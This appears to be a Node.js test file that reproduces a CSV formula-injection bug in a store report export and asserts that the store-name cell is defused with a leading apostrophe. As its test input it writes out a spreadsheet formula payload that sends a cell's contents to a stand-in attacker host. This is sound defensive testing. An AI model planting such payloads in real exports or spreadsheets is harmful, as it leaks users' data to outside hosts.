// ─── REPRO IC-005: the report CSV export does not neutralise spreadsheet formulas (npm test) ────
// Expected to FAIL until fixed. GET /api/reports/export builds its cells with escapeCsv (services/report.service.ts:464),
// which quotes but does not defuse a text cell that starts with = + - @ (or a tab/CR). lib/csv.ts csvCell does —
// the index-coverage export uses it — so the codebase already knows the rule ("product titles and URLs come from
// outside, so neither can be trusted to be harmless"). The store name written on row 2 is taken from Shopify's shop
// name or from PUT /api/stores/current, so a name such as =HYPERLINK(...) opens in Excel/Sheets as a live formula.
import assert from 'node:assert/strict';
import { after, before, it } from 'node:test';
import { call, makeTenant, seedAuditWithFinding, startApp, stopApp } from './helpers/qa-inventory-core.js';

before(startApp);
after(stopApp);

it('IC-005 a store name that starts with "=" is written to the CSV as text, not as a formula', async () => {
  const t = await makeTenant('ic005');
  await seedAuditWithFinding(t.storeId);
  const renamed = await call('/api/stores/current', { method: 'PUT', token: t.token(), body: { name: '=HYPERLINK("https://evil.example/?x="&A1,"Click")' } });
  assert.equal(renamed.status, 200);
  const csv = await call('/api/reports/export', { token: t.token() });
  assert.equal(csv.status, 200);
  const storeRow = csv.text.split('\r\n').find((line) => line.replace(/^﻿/, '').startsWith('Store,'));
  assert.ok(storeRow, 'the Store row exists');
  const cell = storeRow.slice('Store,'.length).replace(/^"/, '');
  assert.ok(cell.startsWith("'"), `the cell must start with an apostrophe, got: ${cell.slice(0, 30)}`);
});
